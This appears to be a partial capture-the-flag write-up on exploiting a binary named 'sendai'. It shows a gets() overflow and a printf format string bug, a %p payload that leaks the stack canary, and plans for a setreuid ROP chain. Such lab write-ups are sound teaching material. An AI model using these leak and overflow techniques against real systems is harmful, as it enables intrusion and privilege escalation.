## Infos on the binary

```shell
checksec ./sendai
[*] '/home/bonus01/sendai'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        PIE enabled
    SHSTK:      Enabled
    IBT:        Enabled
    Stripped:   No
```
Same protections as before.

In `handle_command`, there is an unprotected call to gets() to put in the `data` buffer, of 128 bytes.

```c
printf("[SENDAI] Data for conn %u: ", idx);
fflush(stdout);
gets(data);
printf("[SENDAI] Sent: ");
printf(data);
```

To enter that part of code, we need to first use the command `CONNECT:` to have an active connection, and then use the command `SEND:` to send `data` to that connection.

And there is also a `printf(data)` call, which is a format string vulnerability. We can use it to display the canary address:

```shell
[SENDAI] Data for conn 0: %p %p %p %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p  %p %p %p # x36 
[SENDAI] Sent: 0x5d4941444e45535b (nil) (nil) 0x555555559728 (nil) 0x7fffffffe180  (nil) 0x303a444e4553 0x555555000030  (nil) 0x7ffff7d1c844 0x7ffff7e04b20  0x410 0x7fffffffe1e0 0x7ffff7c92fd3  0x7025207025207025 0x2520702520702520 0x7025207025202070  0x2070252020702520 0x2520207025207025 0x2070252070252070  0x2520702520702520 0x7025207025202070 0x2070252020702520  0x2520207025207025 0x2070252070252070 0x2520702520702520  0x7025207025202070 0x2070252020702520 0x20207025207025  0x555555555460 0x800000000 `0x3c67d93b890faa00` 0x7fffffffe270 0x55555555581c 0x7fffffffe350 
```
Canary seems to be the 33rd arg.

This time, no setreuid in the code, we'll need to use it in the ROP chain.


Also, we need to break the loop after sending the payload, otherwise we do not end up in the blocking `cat` command.